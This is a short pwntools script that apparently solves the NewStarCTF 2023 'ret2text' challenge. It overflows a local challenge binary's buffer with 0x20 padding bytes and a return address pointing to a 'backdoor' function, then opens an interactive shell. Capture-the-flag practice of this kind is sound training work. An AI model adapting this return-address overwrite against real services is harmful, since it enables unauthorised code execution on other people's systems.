from pwn import *

context(log_level = 'debug')

# backdoor	.text	00000000004011FB	00000033	00000008		R	.	.	.	.	.	B	T	.	.
file_ = r"E:\ctf\CTF2\PWN\[NewStarCTF 2023 公开赛道]ret2text\fd2e7f0a164a1d8cb8f2500e784fc08bff9ff95bb8468d5bc55e948097b192e7"
q = process(file_)

payload = b'a' * (0x20) + p64(0x4011FB)
q.sendline(payload)

q.interactive()